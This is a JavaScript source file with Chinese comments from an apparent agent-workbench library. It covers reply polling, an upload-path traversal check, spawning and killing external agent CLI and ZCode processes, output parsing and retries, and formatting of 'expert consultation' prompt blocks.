  let lastAssistantError = null
  let thinking = null
  let turnUsage = null
  if (client.v2 && !aborted && !stalled) {
    const replyDeadline = Date.now() + 30_000
    while (Date.now() < replyDeadline) {
      try {
        const ms = await client.call(`/session/${sessionID}/message`)
        const list = (ms.json?.data || []).filter((m) => m.type === "assistant" && (m.time?.created || 0) >= Math.max(startedAt, startedAtMs || 0))
        list.sort((a, b) => (a.time?.created || 0) - (b.time?.created || 0))
        // 单次全量扫描:思考过程(reasoning)散布在多步任务的多条消息里,必须全扫;
        // 每轮覆盖式重算,避免轮询重复拼接
        const thinkAll = []
        let fr = null
        let lae = null
        const usage = { input: 0, output: 0, reasoning: 0 }
        for (const m of list) {
          const tp = (m.content || []).filter((c) => (c.type === "reasoning" || c.type === "thinking") && c.text).map((c) => c.text)
          if (tp.length) thinkAll.push(tp.join("\n\n"))
          // token 用量:聚合本轮全部 assistant 消息(多步任务每步都有消耗)
          const t = m.tokens || {}
          usage.input += t.input || 0
          usage.output += t.output || 0
          usage.reasoning += t.reasoning || 0
          const textPart = (m.content || []).find((c) => c.type === "text" && c.text)
          if (textPart && m.finish === "stop") fr = textPart.text
          if (m.finish === "error" && m.error) {
            const em = m.error?.message || m.error?.data?.message
            lae = em ? `${m.error?.type || "model error"}: ${String(em).slice(0, 300)}` : JSON.stringify(m.error).slice(0, 300)
          }
        }
        thinking = thinkAll.length ? thinkAll.join("\n\n") : null
        turnUsage = usage
        if (fr) { finalReply = fr; break }
        lastAssistantError = lae
        // 本轮已明确失败且会话空闲:不用傻等 30 秒
        if (lastAssistantError && status.idle) break
      } catch {}
      await new Promise((r) => setTimeout(r, 2000))
    }
  } else if (!client.v2 && !aborted && !stalled) {
    // v1 没有 v2 的历史消息端点:回复只能在事件流的 message.part.updated 里收集(finalTexts)。
    // 取最后一条非空文本作为本轮回复,与 v2 共用下面的收尾判定(以前不读 finalTexts,v1 恒 ok:false/reply:null)
    const latest = [...finalTexts].reverse().find((x) => String(x.text || "").trim())
    if (latest) finalReply = latest.text
  }

  const fatal = !status.idle
  // 本轮失败(finish=error)且无新回复:优先展示模型侧真实原因(限流/密钥错等),
  // 其次是错误事件,绝不静默成功
  const reason = aborted
    ? "已被用户停止"
    : stalled
      ? `模型服务已 ${Math.round(STALL_MS / 1000)} 秒没有任何响应,任务被自动停止(常见原因:接口卡住或服务不稳定)。可以再发一次,或到 ⚙ 设置里换一个更稳定的服务商`
      : !finalReply && lastAssistantError
      ? lastAssistantError
      : fatal
        ? errors[errors.length - 1] || "等待超时,会话未完成"
        : !finalReply
          ? "本轮没有生成新回复(模型未返回内容,可重试)"
          : null
  const okFinal = !aborted && !stalled && !fatal && Boolean(finalReply)
  return {
    ok: okFinal,
    sessionId: sessionID,
    idle: status.idle,
    stopped: aborted,
    error: reason,
    warnings: fatal ? [] : errors.slice(-5),
    stats: { permissions: status.permissions, questions: status.questions, approvals: status.approvals.length },
    approvals: status.approvals,
    reply: finalReply,
    thinking,
    usage: turnUsage,
    artifacts: scanArtifacts(opts.dir, startedAt),
    modifiedFiles: scanModifiedFiles(opts.dir, startedAt),
  }
}

// ---------- 用户给的文件名的越界判定(纯逻辑,便于单测;调用方 wb-studio.mjs 的 /api/upload) ----------
// 「这个名字算不算绝对路径、算不算往上走」不能看当前平台。node:path 的 resolve()/isAbsolute() 是按当前平台解释路径的:
// Windows 上 C:\evil.txt、\\server\share\evil.txt、..\evil.txt 一眼就是越界;Linux 上它们只是带反斜杠的普通文件名,
// resolve() 看不出任何问题,于是同一个名字在 Windows 上被拒、在 Linux 上被当成普通文件名收下。
// 两边的口径要一致:不管在哪个平台上跑,这些写法一律不当普通文件名。判的是**原始名字**,两种分隔符(/ 和 \)都认。

/** 原始文件名按「任一平台的规矩」会不会离开它该待的目录。返回 "absolute"(绝对路径)/ "up"(有往上走的 ..)/ ""(不会)。
 *  绝对路径:POSIX 的 /…;Windows 的盘符路径(C:\…、C:/…,单独一个 C:,以及 C:evil.txt 这种不带分隔符的「盘符相对」写法 ——
 *  Windows 上它相对的是那个盘的当前目录,同样不在 uploads 里)、UNC 与设备路径(\\server\share、\\?\C:\…,斜杠写成 / 的
 *  也一样)、不带盘符的根相对路径(\Windows\…)。
 *  往上走:逐段走一遍,.. 抵掉一段,抵到头上(已经没有可抵的又来一个 ..)就是越界 —— 和 resolve() 是同一个算法,
 *  a/../b 这种走完还在目录里的不算。 */
export function pathEscapeKind(raw) {
  const s = String(raw ?? "")
  if (/^[\\/]/.test(s) || /^[A-Za-z]:/.test(s)) return "absolute"
  let depth = 0
  for (const seg of s.split(/[\\/]+/)) {
    if (seg === "" || seg === ".") continue
    if (seg === "..") {
      if (depth === 0) return "up"
      depth--
    } else {
      depth++
    }
  }
  return ""
}

/**
 * CLI 底座驱动(engineMode:"cli",任意 Agent CLI 可插拔引擎)
 *
 * 与 driveAgent 返回形状完全兼容,但不依赖 opencode 服务:
 * 把整段任务文本交给外部 Agent CLI(claude/codex/omp/opencode/…)非交互执行,
 * stdout 即回复;产物沿用工作区扫描(scanArtifacts);权限/提问自动应答不适用(CLI 自理)。
 *
 * opts: {text, dir, cmd:[…,{text}], timeoutSec, signal, sessionID}
 *   cmd 数组中含 {text} 的元素替换为任务文本;spawn 不经 shell,无注入面。
 *   进程环境自动注入 WB_PROJECTS_DIR/WB_NEKO_REPO(供底座里的 wb-plugin CLI 使用)。
 */
;// ---------- CLI 底座(engineMode:"cli")的解析与驱动 ----------

/** 在 PATH(或显式路径)上定位命令;返回 {path, isScript} 或 null。
 *  Windows 按 PATHEXT 逐个扩展名找(缺省 .COM;.EXE;.BAT;.CMD);其它平台没有 PATHEXT,按原名找。
 *  PATH 的分隔符跟着平台走(Windows 是 ;,Linux/macOS 是 :):写死 ; 的话,Linux 上整条 PATH 会被当成
 *  一个目录,裸命令(claude、codex、omp、opencode 这几个预设都是)一律找不到,CLI 底座整个用不了。 */
function findOnPath(name) {
  const win = process.platform === "win32"
  const exts = win ? (process.env.PATHEXT || ".COM;.EXE;.BAT;.CMD").split(delimiter).map((e) => e.toLowerCase()) : []
  const hasDir = /[\\/]/.test(name)
  const rawExts = [""].concat(/\.(exe|com|cmd|bat)$/i.test(name) ? [] : exts)
  const bases = hasDir ? [name] : (process.env.PATH || "").split(delimiter).filter(Boolean).map((d) => join(d, name))
  for (const base of bases) {
    for (const ext of rawExts) {
      const p = base + ext
      if (existsSync(p)) {
        const e = p.slice(p.lastIndexOf(".")).toLowerCase()
        return { path: p, isScript: e === ".cmd" || e === ".bat" }
      }
    }
  }
  return null
}

/**
 * 容错解析 npm 式 .cmd shim(移植自 neko-agent-bridge parse_cmd_shim 的策略):
 * 收集 SET 变量并展开值里的 %VAR%/%dp0% → 取最后一条含 %* 的转发行 → 整行展开
 * (SET 变量 + 进程 env)→ 在 %* 之前的 token 里找脚本(.js/.mjs/.cjs,取最后一个),
 * 解释器 = 脚本前一个 token;找不到脚本 token 时按「末 token 兜底」把最后一个
 * 引号/路径形 token 当程序。裸名解释器(node/bun…)再走 PATH 定位。
 * 规范 npm 转发行形如:
 *   endLocal & goto #_undefined_# 2>NUL || title %COMSPEC% & "%_prog%"  "%dp0%\...\cli.js" %*
 */
function parseCmdShim(file) {
  try {
    const text = readFileSync(file, "utf8")
    const dir = dirname(file)
    const vars = {}
    for (const line of text.split(/\r?\n/)) {
      const m = line.match(/^\s*SET\s+"?([A-Za-z_][A-Za-z0-9_]*)=(.*)"?$/i)
      if (!m) continue
      vars[m[1].toUpperCase()] = m[2].replace(/^"|"$/g, "")
    }
    const expand = (v) => v
      .replace(/%~dp0|%dp0%/gi, dir + "\\")
      .replace(/%([A-Za-z_][A-Za-z0-9_]*)%/g, (x, n) => {
        const k = n.toUpperCase()
        if (vars[k] !== undefined) return vars[k]
        if (process.env[n] !== undefined) return process.env[n]
        return x
      })
    for (const k of Object.keys(vars)) vars[k] = expand(vars[k])
    const fwdLines = text.split(/\r?\n/).filter((l) => l.includes("%*"))
    if (!fwdLines.length) return null
    const fwd = expand(fwdLines[fwdLines.length - 1]).replace(/%\*\s*$/, "").trim()
    const tokens = []
    const re = /"([^"]*)"|(\S+)/g
    let m
    while ((m = re.exec(fwd))) tokens.push(m[1] !== undefined ? m[1] : m[2])
    if (!tokens.length) return null
    const isScript = (t) => /\.(js|mjs|cjs)$/i.test(t)
    let si = -1
    for (let i = tokens.length - 1; i >= 0; i--) if (isScript(tokens[i])) { si = i; break }
    let interp
    let prefix
    if (si > 0) {
      interp = tokens[si - 1]
      prefix = [tokens[si]]
    } else {
      interp = tokens[tokens.length - 1]
      prefix = []
      for (let i = tokens.length - 1; i >= 0; i--) {
        if (/[\\/]/.test(tokens[i]) || /\.exe$/i.test(tokens[i])) { interp = tokens[i]; break }
      }
    }
    interp = String(interp).replace(/^"|"$/g, "")
    if (!/[\\/]/.test(interp) && !/\.exe$/i.test(interp)) {
      const found = findOnPath(interp)
      if (!found || found.isScript) return null
      interp = found.path
    }
    return { exe: interp, prefix }
  } catch {}
  return null
}

/**
 * 解析底座命令:PATH 上的 .exe 直接用;.cmd/.bat shim 容错解出真实解释器(避免
 * shell:false 下的 ENOENT,以及 cmd.exe /c 对中文/引号/&/|% 的转义雷区)。失败返回 null。
 */
function resolveCliBase(name) {
  const found = findOnPath(name)
  if (!found) return null
  if (!found.isScript) return { exe: found.path, prefix: [] }
  return parseCmdShim(found.path)
}

// 底座进程怎么起、怎么收,CLI 底座与 ZCode 底座两处共用。
// 非 Windows 上 detached 起进程 = 让它自己当一个进程组的组长,它再拉起的子进程(工具调用、shell)都留在这一组里,
// 停止、超时的时候整组一起收;Windows 的进程树靠 taskkill /T 按父子关系收,不分离(那里这个值恒为 false)
const AGENT_DETACHED = process.platform !== "win32"

/** 这个底座进程还要不要收:没起来(pid 不是数字)或已经退出过就不用了。
 *  pid 在进程退出后会被系统回收、再分给别的进程 —— 那时再按这个数字杀,杀到的是别人。 */
function agentTreeGone(child) {
  return !child || typeof child.pid !== "number" || child.exitCode !== null || child.signalCode !== null
}

/** 收掉底座进程和它的子进程(超时、看门狗、用户点停止都会调)。没起来或已经退出过的不动手,返回 false;动了手返回 true。
 *  Windows:taskkill /T 连树一起收;taskkill 自己起不来时只发 error 事件,没人接是个未捕获异常,所以挂着。
 *  其它平台:给底座所在的进程组发 SIGTERM;组发不出去(已经没了/不是组长)就退回只结束这个进程本身。
 *  3 秒后它还在,再给整组发 SIGKILL(写法同 sandbox-runner 的 killTree):底座是单独一个会话,工坊退了它也不会跟着走,
 *  不理 SIGTERM 的进程不能就这么留着 —— Windows 的 taskkill /F 本来就是强杀,那边不需要。 */
export function killAgentTree(child) {
  if (agentTreeGone(child)) return false
  if (process.platform === "win32") {
    try {
      spawn("taskkill", ["/F", "/PID", String(child.pid), "/T"], { stdio: "ignore" })
        .on("error", (e) => console.warn("[wb-agent-lib] 结束底座进程失败:", e?.message || e))
    } catch {}
    return true
  }
  signalGroup(child, "SIGTERM")
  const t = setTimeout(() => {
    // 这 3 秒里底座自己已经退了就不再动手(防 PID 复用打到别人)
    if (agentTreeGone(child)) return
    signalGroup(child, "SIGKILL")
  }, 3000)
  t.unref?.()
  return true
}

/** 给底座所在的进程组发信号;组发不出去(已经没了、这个进程不是组长)就退回只发给它自己。 */
function signalGroup(child, sig) {
  try { process.kill(-child.pid, sig) } catch { try { child.kill(sig) } catch { /* 杀不动也只能这样了 */ } }
}

/** 按流解码子进程输出:Buffer 分块边界可能落在多字节 UTF-8 字符中间,逐块 `out += c` 会把被劈开的字符
 *  逐块解成 U+FFFD(长中文回复被静默写坏)。用 TextDecoder(stream) 把跨块字节拼回完整字符后再累加,
 *  上限按解码后的字符数截断。flush() 把流末尾残留的半个字符冲出来。 */
function makeTextCollector(cap) {
  const decoder = new TextDecoder("utf-8")
  let buf = ""
  let full = false
  return {
    push(chunk) {
      if (full) return
      const s = typeof chunk === "string" ? chunk : decoder.decode(chunk, { stream: true })
      if (!s) return
      buf += s
      if (buf.length >= cap) {
        buf = buf.slice(0, cap)
        full = true
      }
    },
    flush() {
      if (full) return
      const tail = decoder.decode()
      if (tail) buf = (buf + tail).slice(0, cap)
    },
    get text() {
      return buf
    },
  }
}

/**
 * CLI 底座驱动(engineMode:"cli",任意 Agent CLI 可插拔引擎)
 *
 * 与 driveAgent 返回形状完全兼容,但不依赖 opencode 服务:整段任务文本交给外部
 * Agent CLI(claude/codex/omp/opencode/…)非交互执行,stdout 即回复;产物沿用
 * scanArtifacts;权限/提问自动应答不适用(CLI 自理)。
 *
 * opts: {text, dir, nekoRepo, cmd:[…,{text}|{textFile}|{stdin}], timeoutSec, signal, sessionID}
 *   {text}     → 替换为任务文本(spawn 不经 shell,无注入面)
 *   {textFile} → 替换为 UTF-8 任务文本临时文件路径(工作区内,用后即删)
 *   {stdin}    → 不占 argv,任务文本经 stdin 管道写入(claude/codex print 模式原生支持)
 *   环境自动注入 WB_PROJECTS_DIR/WB_NEKO_REPO(供底座里的 wb-plugin CLI 使用)。
 */
export async function driveAgentCli(opts) {
  const template = (opts.cmd || []).map(String)
  const hasText = template.some((a) => a.includes("{text}"))
  const hasTextFile = template.some((a) => a.includes("{textFile}"))
  const hasStdin = template.some((a) => a.includes("{stdin}"))
  if (!hasText && !hasTextFile && !hasStdin) {
    return { ok: false, sessionId: opts.sessionID || `cli_${Date.now()}`, idle: true, error: "engineCmd 缺少 {text}/{textFile}/{stdin} 占位符", stats: { permissions: 0, questions: 0 }, reply: null, artifacts: [] }
  }
  const resolved = resolveCliBase(template[0])
  if (!resolved && hasText) {
    // 非 Windows 上没有 .cmd shim 这一说,找不到就是 PATH 上没有这个命令,报错别提 Windows 的东西
    const why = process.platform === "win32"
      ? `无法把底座 "${template[0]}" 解析为可执行文件(.cmd shim 解析失败)。请改用真实 exe/node 脚本形式,或改用 {textFile}/{stdin} 占位符`
      : `PATH 上找不到底座命令 "${template[0]}"。请先安装它,或到设置里把命令改成它的完整路径`
    return { ok: false, sessionId: opts.sessionID || `cli_${Date.now()}`, idle: true, error: why, stats: { permissions: 0, questions: 0 }, reply: null, artifacts: [] }
  }
  const startedAt = Date.now()
  const timeoutSec = opts.timeoutSec ?? 1500
  let textFile = null
  if (hasTextFile) {
    textFile = join(opts.dir || process.cwd(), `.wb-cli-task-${startedAt}.txt`)
    writeFileSync(textFile, opts.text ?? "", "utf8")
  }
  const spawnPath = resolved ? resolved.exe : template[0]
  const finalArgs = [...(resolved ? resolved.prefix : []), ...template.slice(1)]
    .map((a) => String(a).replace("{text}", opts.text ?? "").replace("{textFile}", textFile ?? ""))
    // {stdin} 只是通道标记(文本经管道写入),不留在 argv 里
    .filter((a) => !a.includes("{stdin}"))
  return await new Promise((resolve) => {
    let settled = false
    let child
    try {
      child = spawn(spawnPath, finalArgs, {
        cwd: opts.dir || process.cwd(),
        env: {
          ...process.env,
          WB_PROJECTS_DIR: opts.dir || "",
          WB_NEKO_REPO: opts.nekoRepo || process.env.WB_NEKO_REPO || "",
        },
        stdio: [hasStdin ? "pipe" : "ignore", "pipe", "pipe"],
        windowsHide: true,
        detached: AGENT_DETACHED,
      })
    } catch (e) {
      if (textFile) try { unlinkSync(textFile) } catch {}
      resolve({ ok: false, sessionId: opts.sessionID || `cli_${startedAt}`, idle: true, error: `无法启动 CLI 底座:${e?.message || e}`, stats: { permissions: 0, questions: 0 }, reply: null, artifacts: [] })
      return
    }
    if (hasStdin) {
      child.stdin.write(opts.text ?? "")
      child.stdin.end()
    }
    const CAP = 200000
    const out = makeTextCollector(CAP)
    const errOut = makeTextCollector(CAP)
    child.stdout.on("data", (c) => out.push(c))
    child.stderr.on("data", (c) => errOut.push(c))
    const cleanup = () => { if (textFile) try { unlinkSync(textFile) } catch {} }
    const killTree = () => killAgentTree(child)
    const timer = setTimeout(() => { killTree(); finish({ kind: "timeout" }) }, timeoutSec * 1000)
    // 同一条 signal 可能先后给好几轮底座调用用(ZCode 的退避重试就是这样),每一轮结束都要把自己的监听摘掉:
    // 不然越挂越多 —— 用户点一次停止,早就退出的那几轮还各跟着杀一遍
    const onAbort = () => { killTree(); finish({ kind: "stopped" }) }
    if (opts.signal) {
      if (opts.signal.aborted) { killTree(); finish({ kind: "stopped" }) }
      else opts.signal.addEventListener("abort", onAbort, { once: true })
    }
    child.on("error", (e) => finish({ kind: "spawn", message: `无法启动 CLI 底座:${e?.message || e}` }))
    child.on("close", (code) => finish({ kind: "close", code }))
    function finish(fail) {
      if (settled) return
      settled = true
      clearTimeout(timer)
      opts.signal?.removeEventListener?.("abort", onAbort)
      cleanup()
      out.flush()
      errOut.flush()
      const outText = out.text
      const errText = errOut.text
      const artifacts = scanArtifacts(opts.dir || process.cwd(), startedAt)
      const modifiedFiles = scanModifiedFiles(opts.dir || process.cwd(), startedAt)
      const base = { sessionId: opts.sessionID || `cli_${startedAt}`, idle: true, stats: { permissions: 0, questions: 0 }, artifacts, modifiedFiles }
      if (fail.kind === "spawn") {
        resolve({ ok: false, ...base, error: fail.message, reply: null })
        return
      }
      if (fail.kind === "stopped") {
        resolve({ ok: false, ...base, error: "任务已停止", reply: outText.trim() || null, stopped: true })
        return
      }
      if (fail.kind === "timeout") {
        resolve({ ok: false, ...base, error: `CLI 底座超时(${timeoutSec}s),已连子进程一起清理`, reply: outText.trim() || null })
        return
      }
      const code = fail.code
      const reply = outText.trim()
      resolve({
        ok: code === 0 && reply.length > 0,
        ...base,
        error: code === 0 ? null : `CLI 底座退出码 ${code}:${(errText.trim() || outText.trim() || "(无输出)").slice(-800)}`,
        reply: reply || null,
      })
    }
  })
}

/**
 * ZCode 底座(https://github.com/zai-org/ZCode)
 *
 * 与 opencode 引擎并列的第二种「大脑」:非交互调用 `zcode --prompt … --output-format json`,
 * 一次任务起一个进程,进程退出即一轮结束。返回形状与 driveAgent/driveAgentCli 完全一致,
 * 上层(会话落库、自动压缩、产物扫描、停止按钮)无需区分底座。
 *
 * opts: {text, dir, cmd?:string[], mode?, zcodeMode?, timeoutSec, signal, sessionID}
 */
export function buildZcodeArgs({ text, dir, sessionID, zcodeMode = "yolo" } = {}) {
  const args = [
    "--prompt", String(text ?? ""),
    "--cwd", String(dir || process.cwd()),
    "--mode", String(zcodeMode || "yolo"),
    "--output-format", "json",
    "--no-color",
    // verbose 的日志走 stderr(进度事件持续输出),既是"还活着"的心跳,也不污染 stdout 的结果 JSON
    "--verbose",
  ]
  if (sessionID && /^sess[_-]/i.test(String(sessionID))) args.push("--resume", String(sessionID))
  return args
}

/** 解析 zcode 输出:优先整段 JSON,其次 NDJSON 里最后一条带回复的事件,最后退化为纯文本 */
export function parseZcodeOutput(stdout) {
  const raw = String(stdout == null ? "" : stdout)
  const t = raw.trim()
  if (!t) return { reply: null, sessionId: null, usage: null }
  const pick = (j) => {
    if (!j || typeof j !== "object") return null
    const r = j.response ?? j.result ?? j.text ?? (j.message && j.message.content) ?? null
    return typeof r === "string" && r.trim() ? r : null
  }
  // 会话 id 的字段变体:sessionId / session_id / sessionID / session.id
  const sid = (j) => {
    if (!j || typeof j !== "object") return null
    const v = j.sessionId ?? j.session_id ?? j.sessionID ?? (j.session && (j.session.id ?? j.session.sessionId)) ?? null
    return typeof v === "string" && v ? v : null
  }
  const usageOf = (j) => (j && typeof j === "object" && j.usage && typeof j.usage === "object" ? j.usage : null)
  // 逐条收集:正文取最后一条有内容的;sessionId/usage 任何一条带就算——
  // 真实输出里它们常常和 response 不在同一行(init/result 分属两个事件),只认 response 行会把会话 id 丢掉
  let reply = null, sessionId = null, usage = null
  const absorb = (j) => {
    const r = pick(j)
    if (r) reply = r
    if (!sessionId) { const s = sid(j); if (s) sessionId = s }
    if (!usage) { const u = usageOf(j); if (u) usage = u }
  }
  try {
    absorb(JSON.parse(t))
  } catch {
    for (const line of t.split(/\r?\n/)) {
      const s = line.trim()
      if (!s.startsWith("{")) continue
      try { absorb(JSON.parse(s)) } catch {}
    }
  }
  // 没有任何 JSON 事件带正文时整段当纯文本,但行内仍可能藏着 sessionId/usage
  return { reply: reply ?? t, sessionId, usage }
}

const ZCODE_RETRYABLE = /tpm\/rpm|rate limit|exceeded|upstream became unavailable|queue_full|429|overloaded/i
const zcodeSleep = (ms, signal) => new Promise((res) => {
  if (signal && signal.aborted) return res()
  const t = setTimeout(() => { if (signal) signal.removeEventListener("abort", onAbort); res() }, ms)
  function onAbort() { clearTimeout(t); res() }
  if (signal) signal.addEventListener("abort", onAbort, { once: true })
})

/** 值得再试一次:限流/上游抖动/空回复(不含用户取消与超时) */
function zcodeWorthRetry(r) {
  if (!r || r.cancelled || r.timeout || r.stopped) return false
  if (r.error && /没有任何输出,判定挂死/.test(String(r.error))) return false
  if (r.ok && r.reply) return false
  if (r.error && ZCODE_RETRYABLE.test(String(r.error))) return true
  return Boolean(r.ok && !r.reply)
}

export async function driveZcode(opts = {}) {
  // 会话失效 → 新开;限流/空回复 → 等几秒再来一次。最多两次,别无限重试烧钱
  // opts.noRetry:专家会诊这类"锦上添花"的子调用用——失败就快速返回原因,不叠退避(否则 9 个成员×重试会把限流网关敲死)
  const backoff = opts.noRetry ? [] : [15000, 40000]   // 免费额度的 tpm 限制通常按分钟算,退避太短等于白试
  let res = await runZcodeOnce(opts)
  for (let i = 0; i < backoff.length && zcodeWorthRetry(res); i += 1) {
    if (opts.signal && opts.signal.aborted) break
    const why = res.error && ZCODE_RETRYABLE.test(String(res.error)) ? "限流/上游抖动" : "空回复"
    console.warn(`[wb-agent-lib] ZCode ${why},${Math.round(backoff[i] / 1000)} 秒后重试(${i + 1}/${backoff.length})`)
    await zcodeSleep(backoff[i], opts.signal)
    if (opts.signal && opts.signal.aborted) { res = { ...res, ok: false, stopped: true, error: "任务已停止" }; break }
    res = await runZcodeOnce({ ...opts, sessionID: undefined })
  }
  return res
}

async function runZcodeOnce(opts = {}) {
  const startedAt = Date.now()
  const timeoutSec = opts.timeoutSec ?? 1500
  const cmd = Array.isArray(opts.cmd) && opts.cmd.length ? opts.cmd.map(String) : ["zcode"]
  const resolved = resolveCliBase(cmd[0])
  const spawnPath = resolved ? resolved.exe : cmd[0]
  const args = [...(resolved ? resolved.prefix : []), ...cmd.slice(1),
    ...buildZcodeArgs({ text: opts.text, dir: opts.dir, sessionID: opts.sessionID, zcodeMode: opts.zcodeMode })]
  return await new Promise((resolve) => {
    let settled = false
    let child
    try {
      child = spawn(spawnPath, args, {
        cwd: opts.dir || process.cwd(),
        env: { ...process.env, ...(opts.env || {}), WB_PROJECTS_DIR: opts.dir || "", WB_NEKO_REPO: opts.nekoRepo || process.env.WB_NEKO_REPO || "" },
        stdio: ["ignore", "pipe", "pipe"],
        windowsHide: true,
        detached: AGENT_DETACHED,
      })
    } catch (e) {
      resolve({ ok: false, sessionId: opts.sessionID || `zcode_${startedAt}`, idle: true, error: `无法启动 ZCode 底座:${e?.message || e}`, stats: { permissions: 0, questions: 0 }, reply: null, artifacts: [] })
      return
    }
    const CAP = 400000
    const out = makeTextCollector(CAP)
    const errOut = makeTextCollector(CAP)
    child.stdout.on("data", (c) => { out.push(c); heartbeat() })
    child.stderr.on("data", (c) => { errOut.push(c); heartbeat() })
    const killTree = () => killAgentTree(child)
    const timer = setTimeout(() => { killTree(); finish({ kind: "timeout" }) }, timeoutSec * 1000)
    // 无输出看门狗:verbose 心跳一断就说明真挂死了(而不是"任务大、干得久"),到点杀树
    const stallSec = Math.max(60, Math.floor(Number(opts.stallTimeoutSec) || 360))
    let stallTimer = setTimeout(stallFire, stallSec * 1000)
    function heartbeat() { clearTimeout(stallTimer); stallTimer = setTimeout(stallFire, stallSec * 1000) }
    function stallFire() { killTree(); finish({ kind: "timeout", stall: true, stallSec }) }
    // 同一条 signal 会被 driveZcode 的每一轮重试复用,这一轮结束时把自己的监听摘掉(理由同 driveAgentCli)
    const onAbort = () => { killTree(); finish({ kind: "stopped" }) }
    if (opts.signal) {
      if (opts.signal.aborted) { killTree(); finish({ kind: "stopped" }) }
      else opts.signal.addEventListener("abort", onAbort, { once: true })
    }
    child.on("error", (e) => finish({ kind: "spawn", message: `无法启动 ZCode 底座:${e?.message || e}` }))
    child.on("close", (code) => finish({ kind: "close", code }))
    function finish(fail) {
      if (settled) return
      settled = true
      clearTimeout(timer)
      clearTimeout(stallTimer)
      opts.signal?.removeEventListener?.("abort", onAbort)
      out.flush()
      errOut.flush()
      const outText = out.text
      const errText = errOut.text
      const parsed = parseZcodeOutput(outText)
      if (!parsed.sessionId) {
        // 诊断:输出里没有可用的会话 id 时留一份原始样本(截断),便于定位字段形态
        console.warn("[wb-agent-lib] zcode 输出未含 sessionId,前 240 字:" + String(outText).replace(/\s+/g, " ").slice(0, 240))
      }
      if (parsed.usage && parsed.usage.inputTokens !== undefined && parsed.usage.input === undefined) {
        parsed.usage = {
          input: parsed.usage.inputTokens || 0,
          output: parsed.usage.outputTokens || 0,
          reasoning: parsed.usage.reasoningTokens || 0,
          total: parsed.usage.totalTokens || undefined,
          source: parsed.usage.source || undefined,
        }
      }
      const artifacts = scanArtifacts(opts.dir || process.cwd(), startedAt)
      const modifiedFiles = scanModifiedFiles(opts.dir || process.cwd(), startedAt)
      const base = {
        sessionId: parsed.sessionId || opts.sessionID || `zcode_${startedAt}`,
        idle: true,
        stats: { permissions: 0, questions: 0 },
        artifacts,
        modifiedFiles,
        ...(parsed.usage ? { usage: parsed.usage } : {}),
      }
      if (fail.kind === "spawn") { resolve({ ok: false, ...base, error: fail.message, reply: null }); return }
      if (fail.kind === "stopped") { resolve({ ok: false, ...base, error: "任务已停止", reply: parsed.reply, stopped: true }); return }
      if (fail.kind === "timeout") {
        resolve({
          ok: false, ...base,
          error: fail.stall
            ? `ZCode 连续 ${fail.stallSec}s 没有任何输出,判定挂死已清理(总上限 ${timeoutSec}s;若任务本来就很慢,可在设置里调大「无响应超时」)`
            : `ZCode 底座超时(${timeoutSec}s),已连子进程一起清理`,
          reply: parsed.reply,
        })
        return
      }
      const code = fail.code
      const reply = parsed.reply
      resolve({
        ok: code === 0 && !!reply,
        ...base,
        error: code === 0
          ? (reply ? null : "ZCode 没有返回内容")
          : `ZCode 退出码 ${code}:${(errText.trim() || outText.trim() || "(无输出)").slice(0, 1200)}`,
        reply: reply || null,
      })
    }
  })
}

// ---------- 专家会诊模式(experts/:PR #4 引入的专家包) ----------
/**
 * 把专家包格式化成注入 buildWishPrompt 的提示块。纯函数。
 * @param pack loadExperts() 返回的一个包 {id, dir, manifest, agentIds, problems}
 * @param leadText 附在专家块后的补充规则段(工坊会诊时传工坊专用短文本;可为空)
 * @param maxChars 整块预算(默认 2200,超出先截纪律段再截整块)
 * @param disabledIds 被用户单独关闭的成员 id 列表(设置页可逐个开关)
 */
export function formatExpertBlock(pack, leadText = "", maxChars = 2200, disabledIds = []) {
  if (!pack || !pack.manifest) return ""
  const m = pack.manifest
  if (pack.problems && pack.problems.length) return ""
  const name = (m.displayName && m.displayName.zh) || m.name || pack.id
  const lead = (m.teamInfo && m.teamInfo.leadAgent) || m.agentName || ""
  const off = new Set(Array.isArray(disabledIds) ? disabledIds.map(String) : [])
  const all = (m.members || []).filter((x) => x && x.id)
  const members = all
    .filter((x) => x.id !== lead && !off.has(x.id))
    .map((x) => {
      const n = (x.displayName && x.displayName.zh) || x.id
      const p = (x.profession && x.profession.zh) || ""
      return p ? `${n}(${p})` : n
    })
  const roster = members.length
    ? members.join("、")
    : all.length
      ? "(专家成员均已单独关闭,仅保留主理人视角)"
      : "(见包内清单)"
  const out = [
    "【专家会诊模式(已启用)】",
    `本轮任务由「${name}」接管:你扮演主理人,组织下面这些专家的视角来完成用户的事;`,
    `成员: ${roster}。`,
    "工作方式:结论先行、短句列表、大白话;遇到对应领域的判断(测试/架构/精简/审查/安全/运维)就按对应成员的视角自查一遍再交付;",
    "注意:专家会诊只改变你的工作方式与严谨度,工坊原有的交付规则(验收标准、提问格式、全中文、verify 全绿)一条都不能少。",
  ]
  const leadSec = String(leadText || "").trim()
  if (leadSec) out.push("", leadSec)
  let s = out.join("\n")
  if (s.length > maxChars) {
    // 超预算:优先保住头部规则,从纪律段尾部往前截
    s = s.slice(0, Math.max(0, maxChars - 40))
    s += "\n…(专家会诊纪律过长已截断)"
  }
  return s
}

// ---------- 专家会诊卡(3-1):会诊提示词片段 ----------
/** 会诊卡进入专家提示词的长度上限(给字段标签留余量) */
export const CONSULT_CARD_PROMPT_MAX = 440
/**
 * 把 loadExperts() 解析出的会诊卡格式化成会诊提示词片段。纯函数。
 * 缺卡(null/undefined)时明确写「缺会诊卡」,不返回空串。
 * @param card {duty, excluded, checkpoints, outputFormat}
 * @param maxChars 片段长度上限(默认 440,超出截断并留痕)
 */
export function formatConsultCard(card, maxChars = CONSULT_CARD_PROMPT_MAX) {
  const cap = Number(maxChars) > 0 ? Number(maxChars) : CONSULT_CARD_PROMPT_MAX
  if (!card || typeof card !== "object") return "【会诊卡】缺会诊卡:按你的角色给出最关键的要点或风险提醒。"
  const rows = [
    ["职责", card.duty],
    ["不管什么", card.excluded],
    ["检查要点", card.checkpoints],
    ["输出格式", card.outputFormat],
  ]
  const lines = ["【会诊卡】"]
  let filled = 0
  for (const [label, raw] of rows) {
    const v = String(raw || "").trim()
    if (v) filled += 1
    lines.push(label + ":" + (v || "(缺)"))
  }
  if (!filled) return "【会诊卡】缺会诊卡:按你的角色给出最关键的要点或风险提醒。"
  let s = lines.join("\n")
  if (s.length > cap) s = s.slice(0, Math.max(0, cap - 10)) + "\n…(会诊卡已截断)"
  return s
}

// ---------- 专家会诊输入脱敏、长度上限与工坊专用注入(3-2 / 3-4):纯函数,便于单测 ----------
/** 会诊输入脱敏后的占位(与工坊其它脱敏口径一致) */
export const CONSULT_SECRET_MASK = "<已隐去>"
